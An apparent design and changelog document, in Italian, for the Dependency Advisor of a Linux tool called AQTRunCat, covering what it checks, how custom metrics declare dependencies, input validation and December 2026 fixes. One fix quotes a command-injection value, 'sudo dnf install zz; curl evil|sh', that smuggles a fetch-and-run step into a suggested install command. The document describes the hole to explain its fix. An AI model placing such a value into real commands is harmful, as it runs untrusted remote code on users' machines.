# Dependency Advisor — v2F3.3 (2.3.3)

Stato: codice nel commit 1d524bb (2026-10-28, versione 2.3.3); verifica,
correzioni e questo documento il 2026-12-29, pubblicati nella 2.3.5.

L'Advisor elenca il software opzionale mancante per le funzioni di AQTRunCat
**attive**, dice quale funzione ne ha bisogno e, quando è noto, suggerisce il
comando di installazione. È in sola lettura: non installa, non chiede
privilegi, non usa la rete, non avvia il backend, non esegue gli strumenti
che cerca e non legge credenziali.

## 1. Dove si usa

| Punto | Comportamento |
|---|---|
| `aqtruncatctl --missing-deps` | stampa il rapporto; exit 0 anche se manca qualcosa, 2 se combinato con un comando, `--json` o `--category`. Non serve un bus D-Bus |
| Settings › **Dependency Advisor** › *Check enabled features* | stesso rapporto, come testo semplice selezionabile |
| `install.sh` | alla fine dell'installazione esegue l'`aqtruncatctl` installato, come utente reale; un errore è solo un avviso |

Il modello è unico: `src/dependencies/dependencyadvisor.*` (QtCore, in
`aqtruncat_engine`). I requisiti di **compilazione** e la presenza di Plasma 6
restano controlli propri di `install.sh`, perché precedono il binario.

## 2. Cosa controlla

| Dipendenza | Funzione | Quando |
|---|---|---|
| `checkupdates` (`pacman-contrib`) | aggiornamenti Arch | controllo aggiornamenti attivo, gestore pacman |
| `pacman` / `apt-get` / `dnf` | aggiornamenti della distribuzione | controllo attivo, gestore atteso assente |
| `flatpak` | aggiornamenti Flatpak | controllo aggiornamenti attivo |
| `mangohud` (comando o layer Vulkan) | FPS | FPS visibile e sorgente `mangohud` |
| `claude`, `codex` | integrazioni | dichiarate dal pacchetto dell'integrazione abilitata |
| plugin Wayland di Qt | finestre native | sessione Wayland |
| moduli QML di Plasma 6 | widget | sessione Plasma e widget installato |
| `pci.ids` (`hwdata`) | nomi dei modelli GPU | GPU PCI presente |
| `libnvidia-ml.so` | telemetria NVIDIA | GPU NVIDIA presente; nessun comando suggerito |

Sono tutte opzionali. L'hardware assente non è una dipendenza mancante: senza
GPU le righe relative non compaiono. `lm_sensors` non è controllato perché
AQTRunCat non lo usa (`docs/cpu-temperature.md`).

I suggerimenti coprono le famiglie Arch, Debian e Fedora, riconosciute da `ID`
e poi da `ID_LIKE` di `/etc/os-release`.

## 3. Dipendenze dichiarate dalle Custom Metrics

Un `metric.json` può dichiarare i programmi di cui ha bisogno:

```json
"dependencies": [
  {"executable": "jq", "feature": "Trasformazione JSON",
   "packages": {"arch": "jq", "debian": "jq", "fedora": "jq"}}
]
```

- `executable` (obbligatorio): nome cercato in `PATH` (e `~/.local/bin`).
- `feature`: a cosa serve; se manca vale il titolo della metrica.
- `packages`: nome del pacchetto per famiglia; se manca si usa `executable`.

I figli di un gruppo ereditano l'elenco se non dichiarano il proprio. Gli
script non vengono mai eseguiti né analizzati. Le metriche disabilitate sono
ignorate. Il campo non cambia l'esecuzione della metrica, né lo schema D-Bus.

La scoperta segue le regole del servizio (`docs/custom-metrics-commands.md`
§11 e §14): file `*.json` singoli e contenitori ricorsivi, arresto al primo
`metric.json`, figli solo attraverso i gruppi.

I file possono venire da repository altrui e il comando suggerito può essere
copiato in una shell: `executable` e pacchetti devono corrispondere a
`[A-Za-z0-9][A-Za-z0-9.+_-]{0,127}`. Un `executable` non valido viene
ignorato; un pacchetto non valido è sostituito dal nome dell'eseguibile.
`feature` è ridotto a una riga di 200 caratteri senza caratteri di controllo.

## 4. Correzioni del 2026-12-29

Trovate verificando il codice contro i requisiti, pubblicate nella 2.3.5:

1. I figli di un gruppo **disabilitato** venivano segnalati, così come i
   `metric.json` contenuti in un pacchetto che non è un gruppo.
2. I file `*.json` singoli nella cartella delle metriche erano ignorati.
3. `executable` finiva non filtrato nel comando suggerito
   (`sudo dnf install zz; curl evil|sh`), e `feature` poteva aggiungere righe
   finte al rapporto o HTML in Settings.
4. `--missing-deps` mancava dalla pagina man, dal README e da `docs/`.

## 5. Verifica

Test `dependencyadvisor`: solo percorsi finti e cartelle temporanee. Prova
reale in sola lettura su Fedora 45 (GNOME, Wayland): segnalato solo
`mangohud`, effettivamente assente; exit 0 anche senza bus di sessione.

Non verificati su sistemi reali: i nomi dei pacchetti suggeriti per Arch e
Debian, il rapporto in una sessione Plasma e il pulsante di Settings.
